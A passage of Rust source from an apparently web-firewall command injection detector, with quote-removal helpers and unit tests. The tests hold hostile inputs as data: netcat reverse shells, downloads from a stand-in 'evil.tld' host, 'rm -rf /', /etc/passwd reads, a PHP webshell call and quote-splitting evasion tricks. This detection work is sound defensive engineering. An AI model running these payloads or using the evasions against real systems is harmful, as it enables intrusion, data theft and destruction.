            word.extend(at, is_shell_quoting(b));
        } else {
            word.end(bytes, at, &mut drop);
        }
        at += 1;
    }
    word.end(bytes, bytes.len(), &mut drop);
    drop.sort_unstable();
    (!drop.is_empty()).then(|| without_offsets(value, &drop))
}

/// The shell word [`without_split_quotes`] is reading: the byte ranges it is
/// made of (more than one when a join inside it was dropped), and whether it
/// holds a quoting byte. Only such a word is looked at again, in buffers that
/// are kept from word to word so that a value with many quoted words (a JSON
/// body) costs no allocation per word.
#[derive(Default)]
struct ShellWord {
    pieces: Vec<Range<usize>>,
    start: Option<usize>,
    quoted: bool,
    chars: Vec<(usize, u8)>,
    enclosed: Vec<bool>,
}

impl ShellWord {
    /// The word byte or quoting byte at `at` belongs to the word.
    fn extend(&mut self, at: usize, quoting: bool) {
        self.start.get_or_insert(at);
        self.quoted |= quoting;
    }

    /// A join starts at `at`: the current piece ends, the word goes on.
    fn cut(&mut self, at: usize) {
        if let Some(start) = self.start.take() {
            self.pieces.push(start..at);
        }
    }

    /// A separator at `at` ends the word: push the offsets of its quoting
    /// bytes that split it, and start the next word.
    fn end(&mut self, bytes: &[u8], at: usize, drop: &mut Vec<usize>) {
        self.cut(at);
        if self.quoted {
            self.chars.clear();
            self.chars.extend(
                self.pieces
                    .iter()
                    .flat_map(|piece| piece.clone().filter_map(|k| bytes.get(k).map(|&b| (k, b)))),
            );
            split_quoting(&self.chars, &mut self.enclosed, drop);
        }
        self.pieces.clear();
        self.quoted = false;
    }
}

const fn is_shell_quoting(b: u8) -> bool {
    matches!(b, b'\\' | b'"' | b'\'' | b'^')
}

const fn is_shell_word(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_'
}

/// Push the offsets of the quoting bytes in one shell `word` (each byte with
/// its offset) that split it; see [`without_split_quotes`]. `enclosed` is
/// scratch space.
fn split_quoting(word: &[(usize, u8)], enclosed: &mut Vec<bool>, drop: &mut Vec<usize>) {
    // A quoting byte is enclosed when its run of quoting bytes has a word
    // byte on both sides. `word` holds only word and quoting bytes, so a run
    // that neither starts the word nor reaches its end is enclosed.
    enclosed.clear();
    enclosed.resize(word.len(), false);
    let mut run_start = None;
    for (k, &(_, b)) in word.iter().enumerate() {
        if is_shell_quoting(b) {
            run_start.get_or_insert(k);
        } else if let Some(start) = run_start.take()
            && start > 0
            && let Some(run) = enclosed.get_mut(start..k)
        {
            run.fill(true);
        }
    }

    // A quote character splits the word when one of them is enclosed and
    // they pair up, as the shell requires of a quote.
    let splits = |quote: u8| {
        let mut quotes = word.iter().zip(enclosed.iter()).filter(|((_, b), _)| *b == quote);
        let count = quotes.clone().count();
        count % 2 == 0 && quotes.any(|(_, inside)| *inside)
    };
    let (single, double) = (splits(b'\''), splits(b'"'));

    for (&(at, b), &inside) in word.iter().zip(enclosed.iter()) {
        let removable = match b {
            b'\'' => single,
            b'"' => double,
            b'\\' | b'^' => inside,
            _ => false,
        };
        if removable {
            drop.push(at);
        }
    }
}

/// Remote Code Execution / Command Injection detection checker.
pub struct RceCheck {
    /// How much request body this detector will read. See [`Lane1BodyBudget`].
    body_budget: Lane1BodyBudget,
}

impl RceCheck {
    /// The detector with **no** body budget — the pre-budget behaviour.
    ///
    /// Not the shipping construction: the engine builds all four detectors
    /// through [`Self::with_body_budget`] with the compiled
    /// `[content_security.lane1]` budget, which defaults to 64 KiB. This
    /// constructor exists for callers that thread no operator config at all —
    /// the G1 parity suite and unit tests — where an unbounded body is what the
    /// frozen comparison needs.
    pub const fn new() -> Self {
        Self {
            body_budget: Lane1BodyBudget::UNLIMITED,
        }
    }

    /// The same detector under an operator-configured Lane 1 body budget.
    #[must_use]
    pub const fn with_body_budget(body_budget: Lane1BodyBudget) -> Self {
        Self { body_budget }
    }
}

impl Default for RceCheck {
    fn default() -> Self {
        Self::new()
    }
}

impl RceCheck {
    /// Every rule that matches `value`, ascending (RCE-001 is 0); empty when a
    /// pattern set failed to compile. RCE-001 counts when its set member or one
    /// of its standalone shapes matches; the copy without shell quoting is a
    /// second value, not part of this one. The exactness test compares it with
    /// the patterns as they were before the linear-time rewrite.
    #[doc(hidden)]
    pub fn matched_rules(&self, value: &str) -> Vec<usize> {
        let (Some(set), Some(netcat), Some(rce_001)) =
            (RCE_SET.as_ref(), RCE_020_RE.as_ref(), RCE_001_MATCHERS.as_ref())
        else {
            return Vec::new();
        };
        let mut rules: Vec<usize> = set
            .matches(value)
            .iter()
            .filter_map(|i| RCE_RULE_OF_SET.get(i).copied())
            .collect();
        if lane1_match::rce_002(value) {
            rules.push(RCE_002_RULE);
        }
        if netcat.is_match(value) {
            rules.push(RCE_020_RULE);
        }
        if rce_001.pipe.is_match(value)
            || rce_001.line.is_match(value)
            || rce_001.quoted.is_match(value)
            || rce_001.pad.is_match(value)
        {
            rules.push(RCE_001_RULE);
        }
        rules.sort_unstable();
        rules.dedup();
        rules
    }

    /// Every regex this detector runs, as the DFA stability test rebuilds them.
    #[doc(hidden)]
    pub fn lane1_regexes() -> Vec<Lane1Regex> {
        vec![
            RCE_SET_REGEX,
            RCE_020_REGEX,
            RCE_001_BASE_REGEX,
            RCE_001_PIPE_REGEX,
            RCE_001_LINE_REGEX,
            RCE_001_QUOTED_REGEX,
            RCE_001_PAD_REGEX,
        ]
    }
}

/// The verdict for `rule` (RCE-001 is 0) found in `location`, with `suffix`
/// appended to the detail.
fn detection(rule: usize, location: &str, suffix: &str) -> DetectionResult {
    let desc = RCE_DESCS.get(rule).copied().unwrap_or("RCE pattern");
    DetectionResult {
        rule_id: Some(format!("RCE-{:03}", rule + 1)),
        rule_name: "RCE".to_string(),
        phase: Phase::Rce,
        detail: format!("{desc} detected in {location}{suffix}"),
    }
}

impl Lane1Detector for RceCheck {
    fn enabled(&self, ctx: &RequestCtx) -> bool {
        ctx.host_config.defense_config.rce
    }

    fn fail_closed(&self) -> Option<DetectionResult> {
        // Fail-closed: the pattern set failed to compile at startup.
        (RCE_SET.is_none() || RCE_020_RE.is_none() || RCE_001_MATCHERS.is_none()).then(|| DetectionResult {
            rule_id: Some("RCE-000".to_string()),
            rule_name: "RCE".to_string(),
            phase: Phase::Rce,
            detail: "fail-closed: RCE pattern set failed to compile at startup".to_string(),
        })
    }

    fn scan_target(&self, location: &str, value: &str) -> Option<DetectionResult> {
        let (Some(set), Some(netcat), Some(rce_001)) =
            (RCE_SET.as_ref(), RCE_020_RE.as_ref(), RCE_001_MATCHERS.as_ref())
        else {
            return None;
        };
        let first = set
            .matches(value)
            .iter()
            .next()
            .and_then(|i| RCE_RULE_OF_SET.get(i).copied());
        // RCE-002 and RCE-020 left the set; each runs only when no lower rule
        // has matched, so the lowest rule of the old set still wins.
        let rule = match first {
            Some(RCE_001_RULE) => Some(RCE_001_RULE),
            _ if lane1_match::rce_002(value) => Some(RCE_002_RULE),
            Some(rule) if rule < RCE_020_RULE => Some(rule),
            _ if value.contains('-') && netcat.is_match(value) => Some(RCE_020_RULE),
            _ => first,
        };
        if let Some(rule) = rule {
            return Some(detection(rule, location, ""));
        }
        if rce_001.scoped_shapes_match(value) {
            return Some(detection(RCE_001_RULE, location, ""));
        }
        // Quote splitting (`;w'h'oami`): the shell joins the pieces back
        // into one word, so RCE-001 looks at the value the way it will.
        without_shell_quoting(value)
            .is_some_and(|unquoted| rce_001.any_shape_matches(&unquoted))
            .then(|| detection(RCE_001_RULE, location, " after shell quote removal"))
    }
}

impl Check for RceCheck {
    fn check(&self, ctx: &RequestCtx) -> Option<DetectionResult> {
        lane1_match::check_request(self, ctx, self.body_budget)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use bytes::Bytes;
    use std::collections::HashMap;
    use std::net::IpAddr;
    use std::sync::Arc;
    use waf_common::{DefenseConfig, HostConfig};

    fn make_ctx(query: &str, body: &str) -> RequestCtx {
        RequestCtx {
            req_id: "test".to_string(),
            client_ip: "127.0.0.1".parse::<IpAddr>().unwrap(),
            client_port: 0,
            method: "POST".to_string(),
            host: "example.com".to_string(),
            port: 80,
            path: "/".to_string(),
            query: query.to_string(),
            headers: HashMap::new(),
            body_preview: Bytes::from(body.to_string()),
            content_length: body.len() as u64,
            is_tls: false,
            host_config: Arc::new(HostConfig {
                defense_config: DefenseConfig {
                    rce: true,
                    ..DefenseConfig::default()
                },
                ..HostConfig::default()
            }),
            geo: None,
        }
    }

    #[test]
    fn detects_pipe_command() {
        let checker = RceCheck::new();
        let ctx = make_ctx("cmd=ls|cat /etc/passwd", "");
        assert!(checker.check(&ctx).is_some());
    }

    #[test]
    fn detects_etc_passwd() {
        let checker = RceCheck::new();
        let ctx = make_ctx("file=../../etc/passwd", "");
        assert!(checker.check(&ctx).is_some());
    }

    #[test]
    fn detects_subshell() {
        let checker = RceCheck::new();
        let ctx = make_ctx("", "cmd=$(id)");
        assert!(checker.check(&ctx).is_some());
    }

    #[test]
    fn allows_clean_request() {
        let checker = RceCheck::new();
        let ctx = make_ctx("action=save&name=hello", "");
        assert!(checker.check(&ctx).is_none());
    }

    #[test]
    fn detects_interpreter_exec_flag() {
        let checker = RceCheck::new();
        for payload in [
            "cmd=sh -c id",
            "cmd=bash -c \"whoami\"",
            "cmd=python -c print(1)",
            "x=perl -e system",
        ] {
            let ctx = make_ctx(payload, "");
            let hit = checker.check(&ctx);
            assert!(hit.is_some(), "interpreter exec flag must be detected: {payload}");
            assert_eq!(
                hit.and_then(|r| r.rule_id).as_deref(),
                Some("RCE-021"),
                "new pattern must be the last rule id (indices below it unchanged): {payload}"
            );
        }
    }

    /// The reported production false positive: an API field list. A pipe next
    /// to the word `id` is a column enumeration, not command injection.
    #[test]
    fn field_list_with_pipes_is_allowed() {
        let checker = RceCheck::new();
        for (query, body) in [
            ("fields=name | id | email", ""),
            ("", r#"{"fields":"name | id | email"}"#),
            ("", "| id | name | php | ruby |\n|----|----|----|----|"),
            ("", r#"{"title":"Home | About | Contact"}"#),
            ("sort=name|id", ""),
            ("", r#"{"filter":"type|id|name"}"#),
            ("", r#"{"encoding":"hex|base64","charset":"utf-8"}"#),
            ("", r#"{"shells":"sh|bash|zsh"}"#),
            ("", r#"{"pets":"cat|fish|dog"}"#),
            ("", r#"{"states":"ab|nc|ny"}"#),
        ] {
            let ctx = make_ctx(query, body);
            assert!(
                checker.check(&ctx).is_none(),
                "field/enumeration list must not fire: {query:?} {body:?}"
            );
        }
    }

    /// Ops / documentation payloads that merely *mention* shell syntax.
    #[test]
    fn documentation_and_ops_text_is_allowed() {
        let checker = RceCheck::new();
        for body in [
            "Use `ls -la` and `git status` to inspect the tree",
            r#"{"tpl":"`code` and `git diff` are inline"}"#,
            r#"{"note":"rm is a Unix command; echo prints text"}"#,
            r#"{"cmd_doc":"cd /tmp && rm -rf build   # pasted shell transcript"}"#,
            r#"{"ticket":"chmod on /srv/app was wrong; please review"}"#,
            r#"{"cookie_like":"sid=abc123; id=42; path=/"}"#,
            r#"{"style":"color:red; background:blue; display:none"}"#,
            r#"{"body":"Please run the migration; then verify the report"}"#,
            r#"{"price":"total is $ (USD) 42 (approx)"}"#,
            r#"{"jq":"$(document).ready(function(){ $('#a').val(1); });"}"#,
            r#"{"snippet":"const m = re.exec(s); el.textContent = m[0];"}"#,
            r#"{"build":"npm run build","start":"node server.js"}"#,
            r#"{"device":"Alexa | Echo Dot","status":"Online | Ready"}"#,
        ] {
            let ctx = make_ctx("", body);
            assert!(checker.check(&ctx).is_none(), "benign document must not fire: {body}");
        }
    }

    /// The tight injection shapes the narrowing must keep: a payload appended
    /// directly to a parameter value.
    #[test]
    fn tight_injection_shapes_still_detected() {
        let checker = RceCheck::new();
        for (query, body) in [
            ("id=1;id", ""),
            ("x=1|whoami", ""),
            ("x=1||id", ""),
            ("x=1&&whoami", ""),
            ("cmd=ls|cat /etc/passwd", ""),
            ("", r#"{"cmd":"1|echo pwned"}"#),
            ("", r#"{"cmd":"x|base64 -d"}"#),
            ("", r#"{"cmd":"x;chmod 777 /tmp/s"}"#),
            ("", r#"{"cmd":"x;mkfifo /tmp/f"}"#),
            ("", r#"{"cmd":"foo;rm -rf /var/www"}"#),
            ("", r#"{"cmd":"x; cat /etc/passwd"}"#),
            ("", r#"{"cmd":"a|nc -e /bin/sh 1.2.3.4 4444"}"#),
            ("", r#"{"cmd":"index.php;wget http://evil.tld/s.sh"}"#),
        ] {
            let ctx = make_ctx(query, body);
            assert!(
                checker.check(&ctx).is_some(),
                "command injection must still fire: {query:?} {body:?}"
            );
        }
    }

    /// `x && rm -rf /` — the Lane1 gap this narrowing closes: a destructive
    /// command reached through a separator that has a space in front of it.
    #[test]
    fn spaced_chain_into_destructive_command_is_detected() {
        let checker = RceCheck::new();
        for body in [
            r#"{"cmd":"x && rm -rf /"}"#,
            r#"{"cmd":"x | base64 -d"}"#,
            r#"{"cmd":"x ; curl -o /tmp/p http://evil.tld/p"}"#,
        ] {
            let ctx = make_ctx("", body);
            assert!(checker.check(&ctx).is_some(), "destructive chain must fire: {body}");
        }
    }

    /// Backtick substitution: an injected value fires, a markdown code span
    /// with a non-shell word does not.
    #[test]
    fn backtick_substitution_narrowed_to_injected_values() {
        let checker = RceCheck::new();
        let hit = make_ctx("", r#"{"cmd":"`id`"}"#);
        assert!(checker.check(&hit).is_some(), "injected backtick must fire");
        let miss = make_ctx("", "the `README.md` file and `MyClass::run()` helper");
        assert!(checker.check(&miss).is_none(), "prose code span must not fire");
    }

    /// `$( … )` narrowing: substitution fires, jQuery / prose do not.
    #[test]
    fn subshell_narrowed_to_tight_form() {
        let checker = RceCheck::new();
        let hit = make_ctx("cmd=$(cat /etc/passwd)", "");
        assert!(checker.check(&hit).is_some(), "command substitution must fire");
        let miss = make_ctx("", r#"{"q":"cost is $ (USD)"}"#);
        assert!(checker.check(&miss).is_none(), "spaced dollar-paren must not fire");
    }

    /// `exec(` still catches a PHP webshell but not a JS method call.
    #[test]
    fn exec_call_ignores_method_invocation() {
        let checker = RceCheck::new();
        let hit = make_ctx("", r#"{"x":"exec($_GET['c'])"}"#);
        assert!(checker.check(&hit).is_some(), "php exec() must fire");
        let miss = make_ctx("", r#"{"x":"const m = pattern.exec(input);"}"#);
        assert!(checker.check(&miss).is_none(), "js .exec() must not fire");
    }

    /// Tool names mentioned in tickets and API documentation are not
    /// invocations. (`curl https://…` is the single most common body an
    /// API-docs product receives.)
    #[test]
    fn tool_names_in_documentation_are_allowed() {
        let checker = RceCheck::new();
        for body in [
            r#"{"doc":"curl https://api.example.com/v1/users -H 'Accept: application/json'"}"#,
            r#"{"doc":"wget https://cdn.example.com/pkg.tar.gz to fetch the bundle"}"#,
            r#"{"note":"run the powershell script on the build agent"}"#,
            r#"{"note":"cmd.exe crashed on the CI runner"}"#,
            r#"{"state":"nc","tag":"e-learning"}"#,
        ] {
            let ctx = make_ctx("", body);
            assert!(
                checker.check(&ctx).is_none(),
                "tool name in prose must not fire: {body}"
            );
        }
    }

    /// …but the invocation shapes of those same tools must still fire.
    #[test]
    fn tool_invocations_still_detected() {
        let checker = RceCheck::new();
        for body in [
            r#"{"cmd":"a;curl -sk -o /tmp/p https://evil.tld/p"}"#,
            r#"{"cmd":"a|wget https://evil.tld/s.sh"}"#,
            r#"{"cmd":"powershell -nop -w hidden -enc SQBFAFgA"}"#,
            r#"{"cmd":"cmd.exe /c whoami"}"#,
            r#"{"cmd":"C:\\Windows\\System32\\cmd.exe"}"#,
            r#"{"cmd":"nc 1.2.3.4 4444 -e /bin/sh"}"#,
            r#"{"cmd":"nc -l -p 4444"}"#,
        ] {
            let ctx = make_ctx("", body);
            assert!(checker.check(&ctx).is_some(), "tool invocation must fire: {body}");
        }
    }

    #[test]
    fn interpreter_without_exec_flag_is_allowed() {
        // A bare interpreter name with no exec flag is not command injection on
        // its own and must not fire this rule.
        let checker = RceCheck::new();
        let ctx = make_ctx("lang=bash&level=beginner", "");
        assert!(checker.check(&ctx).is_none());
    }

    fn rule_of(query: &str, body: &str) -> Option<String> {
        RceCheck::new().check(&make_ctx(query, body)).and_then(|r| r.rule_id)
    }

    /// A short command behind a lone `|` fires when the token in front of the
    /// pipe looks like the value an injection is appended to, or when the pipe
    /// opens the value.
    #[test]
    fn lone_pipe_before_short_command_behind_a_value_is_detected() {
        for (query, body) in [
            ("host=127.0.0.1|id", ""),
            ("", "127.0.0.1|id"),
            ("", r#"{"host":"10.0.0.1|ls"}"#),
            ("file=report.txt|cat", ""),
            ("host=example.com| id", ""),
            ("path=/var/tmp|ls", ""),
            ("host=|id", ""),
            ("", r#"{"cmd":"|php"}"#),
        ] {
            assert_eq!(
                rule_of(query, body).as_deref(),
                Some("RCE-001"),
                "lone pipe must fire: {query:?} {body:?}"
            );
        }
    }

    /// The same shape behind a plain word or a pipe-delimited list is a field
    /// list, as before.
    #[test]
    fn lone_pipe_after_a_word_stays_clean() {
        for query in ["sort=name|id", "cols=name|ls", "x=| id |", "fields=id|name|email"] {
            assert!(rule_of(query, "").is_none(), "field list must not fire: {query}");
        }
    }

    /// A line break is a command separator for every command class.
    #[test]
    fn newline_separator_is_detected() {
        for body in [
            "127.0.0.1\nid",
            "127.0.0.1\r\nid",
            "host=10.0.0.1\nwhoami",
            "x=1\ncat /etc/hosts",
            "1\nls -la",
            "1\nnc 10.0.0.9 4444",
            "example.com\ncurl http://evil.tld/x",
            "\nid",
            "host=\nuname -a",
        ] {
            assert_eq!(
                rule_of("", body).as_deref(),
                Some("RCE-001"),
                "newline-separated command must fire: {body:?}"
            );
        }
    }

    /// Multi-line text puts a line break after every line; none of these is a
    /// command line behind an injected value.
    #[test]
    fn multi_line_text_stays_clean() {
        for body in [
            "Skills:\npython\nruby\nperl",
            "Animals:\ncat\ndog",
            "Hello\ncat food is on sale",
            "Hi team,\ncurl is failing on the build box",
            "metadata:\n  id: 5\n  name: demo",
            "{\n  \"host\": \"10.0.0.1\",\n  \"id\": 7,\n  \"ls\": [1, 2]\n}",
            "version 2\ncurl: (7) Failed to connect",
            "Steps to reproduce:\ncd /srv/app\nls -la",
            "order=42\ncat litter, large bag",
        ] {
            assert!(rule_of("", body).is_none(), "multi-line text must not fire: {body:?}");
        }
    }

    /// Quote splitting: the shell joins the pieces back into one word.
    #[test]
    fn quote_split_commands_are_detected() {
        for (query, body) in [
            ("host=127.0.0.1;w'h'oami", ""),
            ("", "127.0.0.1;c'u'rl http://evil/x"),
            ("", "127.0.0.1;w\"g\"et http://evil/x"),
            ("", "127.0.0.1;n'c' evil 9001"),
            ("", "127.0.0.1;u'n'ame -a"),
            ("", "127.0.0.1;\"w\"hoami"),
            ("", "127.0.0.1;n\\c 10.0.0.9 4444"),
            ("", "127.0.0.1;who^ami"),
            ("", r#"{"cmd":"x;w'h'oami"}"#),
            ("", "127.0.0.1|i''d"),
        ] {
            let hit = RceCheck::new().check(&make_ctx(query, body));
            assert_eq!(
                hit.as_ref().and_then(|r| r.rule_id.as_deref()),
                Some("RCE-001"),
                "quote-split command must fire: {query:?} {body:?}"
            );
        }
    }

    /// Quotes that wrap a whole word (a quoted CSV field, a JSON string) and
    /// lone apostrophes (contractions) are not quote splitting, and removing
    /// them would invent separators and commands the text does not contain.
    #[test]
    fn quoting_that_does_not_split_a_word_stays_clean() {
        for body in [
            "\"name\";\"id\";\"email\"\n\"Ann\";\"7\";\"ann@example.org\"",
            "\"Name\";\"id\";\"O'Brien\"",
            r#"{"delimiter":";","id":42}"#,
            "ok; i'd say yes",
            "Sure; i'd love to, it's fine",
            "rock'n'roll; it's fine",
            "It's the user's choice; I'd say 'yes'.",
        ] {
            assert!(rule_of("", body).is_none(), "quoting must not fire: {body:?}");
        }
    }

    #[test]
    fn shell_quote_removal_is_word_scoped() {
        assert_eq!(without_shell_quoting("plain text").as_deref(), None);
        assert_eq!(without_shell_quoting(";w'h'oami").as_deref(), Some(";whoami"));
        assert_eq!(without_shell_quoting(";n'c' x").as_deref(), Some(";nc x"));
        assert_eq!(without_shell_quoting(";\"w\"hoami").as_deref(), Some(";whoami"));
        assert_eq!(without_shell_quoting("n\\c who^ami").as_deref(), Some("nc whoami"));
        assert_eq!(
            without_shell_quoting(r#"{"q":"x;w'h'oami"}"#).as_deref(),
            Some(r#"{"q":"x;whoami"}"#)
        );
        // Whole-word quotes, lone apostrophes and unpaired quotes stay.
        assert_eq!(without_shell_quoting("\"a\";\"id\"").as_deref(), None);
        assert_eq!(without_shell_quoting("i'd").as_deref(), None);
        assert_eq!(without_shell_quoting("w'h'o'ami").as_deref(), None);
        assert_eq!(without_shell_quoting(";'whoami'").as_deref(), None);
        // Multi-byte text around the removed bytes survives intact.
        assert_eq!(without_shell_quoting("é;c'u'rl ü").as_deref(), Some("é;curl ü"));
    }

    /// Shape 6: a command word wrapped whole in quotes behind a separator,
    /// with an argument, or ending the value (`whoami`, `uname`).
    #[test]
    fn whole_quoted_command_after_a_separator_is_detected() {
        for (query, body) in [
            ("host=192.0.2.1;'whoami'", ""),
            ("host=192.0.2.1;'whoami'&port=80", ""),
            ("", "192.0.2.1;'whoami'"),
            ("", "192.0.2.1;\"uname\" -a"),
            ("", "192.0.2.1;'curl' http://example.invalid/x"),
            ("", "192.0.2.1|'cat' /etc/hosts"),
            ("", "192.0.2.1\n'uname' -a"),
            ("", r#"{"host":"192.0.2.1;'whoami'"}"#),
            // Blanks in front of the separator, as branch (d) allows.
            ("", "192.0.2.1 ;'curl' http://example.invalid/x"),
            ("", "192.0.2.1   &&'whoami'"),
            // A JSON-escaped double quote around the word.
            ("", r#"{"host":"192.0.2.1;\"curl\" http://example.invalid/x"}"#),
            ("", r#"{"host":"192.0.2.1;\"whoami\""}"#),
            ("", r#"{"host":"192.0.2.1 ;\"uname\" -a"}"#),
            // Any run of blanks other than a line break in front of the
            // separator: four or more blanks, a tab run, VT, FF, NBSP.
            ("", "192.0.2.1    ;'curl' http://example.invalid/x"),
            ("", "192.0.2.1\t\t\t\t\t&&'whoami'"),
            ("", "192.0.2.1\x0b;'curl' http://example.invalid/x"),
            ("", "192.0.2.1\x0c ;\"uname\" -a"),
            ("", "192.0.2.1\u{a0};'whoami'"),
            ("", r#"{"host":"192.0.2.1    ;\"curl\" http://example.invalid/x"}"#),
        ] {
            assert_eq!(
                rule_of(query, body).as_deref(),
                Some("RCE-001"),
                "whole-quoted command must fire: {query:?} {body:?}"
            );
        }
    }

    /// A quoted word behind a separator that is not followed by an argument
    /// or the end of the value is a CSV field or prose.
    #[test]
    fn whole_quoted_word_in_text_stays_clean() {
        for body in [
            "x;'whoami' is a command",
            "x;'curl' is a tool",
            "\"tool\";\"curl\"",
            "tool,'curl','wget'",
            "Options: \"bash\"; \"zsh\"; \"fish\"",
            "Use 'curl' or 'wget'; either works.",
            "Item 3 ;'curl' is great",
            r#"{"note":"a ;\"curl\" is a tool"}"#,
            r#"{"csv":"\"tool\";\"curl\"\n"}"#,
            // The same behind a padded separator.
            "x    ;'whoami' is a command",
            "Item 3      ;'curl' is great",
            "name    ;\"id\"    ;\"cat\" food",
            "\"tool\"\t\t;\"curl\"",
        ] {
            assert!(rule_of("", body).is_none(), "quoted word must not fire: {body:?}");
        }
    }

    /// A shell skips blank lines and trailing blanks around a line break.
    #[test]
    fn newline_separator_with_blank_padding_is_detected() {
        for body in [
            "192.0.2.1\n\n\nid",
            "192.0.2.1 \nid",
            "192.0.2.1\t\nid",
            "192.0.2.1\n \nid",
            "192.0.2.1\r\n\r\nuname -a",
            // Any amount of padding, vertical tab and form feed included.
            "192.0.2.1     \nid",
            "192.0.2.1\n\n\n\n\n\n\n\n\n\nid",
            "192.0.2.1\n         id",
            "192.0.2.1\x0b\nid",
            "192.0.2.1\x0c\nid",
        ] {
            assert_eq!(
                rule_of("", body).as_deref(),
                Some("RCE-001"),
                "padded newline-separated command must fire: {body:?}"
            );
        }
    }

    /// Blank lines in ordinary multi-line text change nothing.
    #[test]
    fn multi_line_text_with_blank_lines_stays_clean() {
        for body in [
            "Order 42\n\n\nid: 7",
            "Room 101\n\ncat litter",
            "Release 1.2\n\n\nls output below",
            "build 7 \nwhoami returned root",
            "version 2\n\ncurl: (7) Failed to connect",
            "Version 2.0     \n\n\n\n\n\n\n\n\n\nls output below",
            "id=42\n\n\n\n\n\n\n\n\n\ncat litter",
            "x=1.5\n          echo works",
        ] {
            assert!(rule_of("", body).is_none(), "multi-line text must not fire: {body:?}");
        }
    }

    /// A shell skips any number of blanks after a separator and between a
    /// command and its argument, and reads a no-break space or vertical tab in
    /// front of a separator as part of the word before it.
    #[test]
    fn unbounded_blanks_around_the_separator_are_detected() {
        for body in [
            "192.0.2.1;      id",
            "192.0.2.1;      uname -a",
            "192.0.2.1&&      whoami",
            "192.0.2.1;     'whoami'",
            "192.0.2.1;\"uname\"      -a",
            "192.0.2.1\u{a0};id",
            "192.0.2.1\x0b;whoami",
            "192.0.2.1\u{3000}&&uname",
        ] {
            assert_eq!(
                rule_of("", body).as_deref(),
                Some("RCE-001"),
                "command behind padding must fire: {body:?}"
            );
        }
    }

    /// A separator in front of a line break, blanks other than a line break
    /// around it, and blanks after the command.
    #[test]
    fn separator_before_a_line_break_is_detected() {
        for body in [
            "192.0.2.1;\nid",
            "192.0.2.1;\n\n\nid",
            "192.0.2.1&&\nwhoami",
            "192.0.2.1|\nid",
            "192.0.2.1 ;\r\n  id",
            "=;\nid",
            "192.0.2.1;\u{a0}\nuname -a",
            "192.0.2.1;\n\tid",
            "192.0.2.1\u{a0}\nid",
            "192.0.2.1\u{2003}\nwhoami",
            "192.0.2.1\n      id     -a",
        ] {
            assert_eq!(
                rule_of("", body).as_deref(),
                Some("RCE-001"),
                "command on the line after a separator must fire: {body:?}"
            );
        }
    }

    /// French typography, padded CSV, multi-line lists and positional
    /// parameters in text.
    #[test]
    fn padded_text_lists_and_placeholders_stay_clean() {
        for body in [
            "Bonjour\u{a0}; cat est un chat",
            "note=voir\u{a0};\u{a0}id",
            r#"{"rows":"1    ; cat    ; dog"}"#,
            "col1    ;    col2\n1    ;    id\n",
            "sku=A-100   ; rm 3",
            "x ;cat 5",
            "Item 3      ;   nc 1 2",
            "pets=dog;\ncat;\nfish",
            "Allergies:peanuts;\ncat\n",
            "a=b;\n\nid\n",
            "x=1;\nid = 5",
            "replace with $1foo and $2bar",
            "total=$100;id=5",
            r"s/(\w+)/$1x/g",
        ] {
            assert!(rule_of("", body).is_none(), "text must not fire: {body:?}");
        }
    }

    /// An expansion that expands to nothing splits a word as quotes do.
    #[test]
    fn empty_expansion_split_commands_are_detected() {
        for body in [
            "192.0.2.1;w$@hoami",
            "192.0.2.1;w$*hoami",
            "192.0.2.1;who$()ami",
            "192.0.2.1;who${}ami",
            "192.0.2.1;wh$'o'ami",
            "192.0.2.1;$'whoami'",
            "192.0.2.1;w``hoami",
            "192.0.2.1;w$1hoami",
            "192.0.2.1;w$9hoami",
            // At the start of the word, and in a run of expansions.
            "192.0.2.1;$1whoami",
            "192.0.2.1;$9uname -a",
            "192.0.2.1;w$1$2hoami",
            "192.0.2.1;w$@$1hoami",
            "192.0.2.1;u$1$2name -a",
        ] {
            assert_eq!(
                rule_of("", body).as_deref(),
                Some("RCE-001"),
                "expansion-split command must fire: {body:?}"
            );
        }
    }

    #[test]
    fn empty_expansions_are_removed() {
        for (value, expected) in [
            (";w$@hoami", ";whoami"),
            (";w$*hoami", ";whoami"),
            (";who$()ami", ";whoami"),
            (";who${}ami", ";whoami"),
            (";wh$'o'ami", ";whoami"),
            (";$'whoami'", ";'whoami'"),
            (";w``hoami", ";whoami"),
            (";w$1hoami", ";whoami"),
            (";wh$9oami", ";whoami"),
            (";$1whoami", ";whoami"),
            (";w$1$2hoami", ";whoami"),
            (";w$@$1hoami", ";whoami"),
            ("$1abc", "abc"),
            // `$10` is `$1` followed by `0` to a shell.
            ("Price: $5; total $10", "Price: ; total 0"),
            ("é$@ü", "éü"),
            // `$1`-`$9` is dropped wherever it is not followed by `.` or `,`:
            // as its own word, before a separator or a quote, at the end.
            ("cost=$1;id=7", "cost=;id=7"),
            ("Price: $5; total", "Price: ; total"),
            ("abc$1", "abc"),
            ("Use $1 and $2 here", "Use  and  here"),
            ("cost: $5", "cost: "),
        ] {
            assert_eq!(without_shell_quoting(value).as_deref(), Some(expected), "{value:?}");
        }
        // Nothing to remove: no expansion, a non-empty one, or a backtick pair
        // that does not sit between two word characters (a code fence).
        for value in [
            "$HOME/x",
            "$(id)",
            "a ``b`` c",
            r#"{"md":"```sh\nls -la\n```"}"#,
            // `$0` is the shell's name; a positional parameter followed by
            // `.` or `,` is a price.
            ";w$0hoami",
            ";$0whoami",
            "$1.50 each",
            "$1,000",
        ] {
            assert_eq!(without_empty_expansions(value).as_deref(), None, "{value:?}");
        }
        assert!(
            rule_of("", r#"{"md":"```bash\nls -la\n```"}"#).is_none(),
            "a Markdown code fence must not fire"
        );
    }

    /// `$!`, `${N}` and its special forms, `$1`-`$9` as a word of their own,
    /// line continuations and empty quote pairs next to a word all expand to
    /// nothing in `sh -c '…'`.
    #[test]
    fn shell_empty_forms_are_removed() {
        for (value, expected) in [
            (";w$!hoami", ";whoami"),
            (";$!id", ";id"),
            (";${1}whoami", ";whoami"),
            (";w${10}hoami", ";whoami"),
            (";w${123456}hoami", ";whoami"),
            (";w${@}hoami", ";whoami"),
            (";w${*}hoami", ";whoami"),
            (";w${!}hoami", ";whoami"),
            (";$1 id", "; id"),
            (";$1;id", ";;id"),
            (";$9\tid", ";\tid"),
            (";$1", ";"),
            // The quote pair the expansion leaves behind goes too.
            (";\"$1\"id", ";id"),
            (";\"$@\"whoami", ";whoami"),
            (";\"\"id", ";id"),
            (";''id", ";id"),
            ("a\"\"b", "ab"),
            ("w'h'o\"\"ami", "whoami"),
            // A backslash-newline joins the lines.
            (";\\\nid", ";id"),
            ("\\\n;id", ";id"),
            (";w\\\nhoami", ";whoami"),
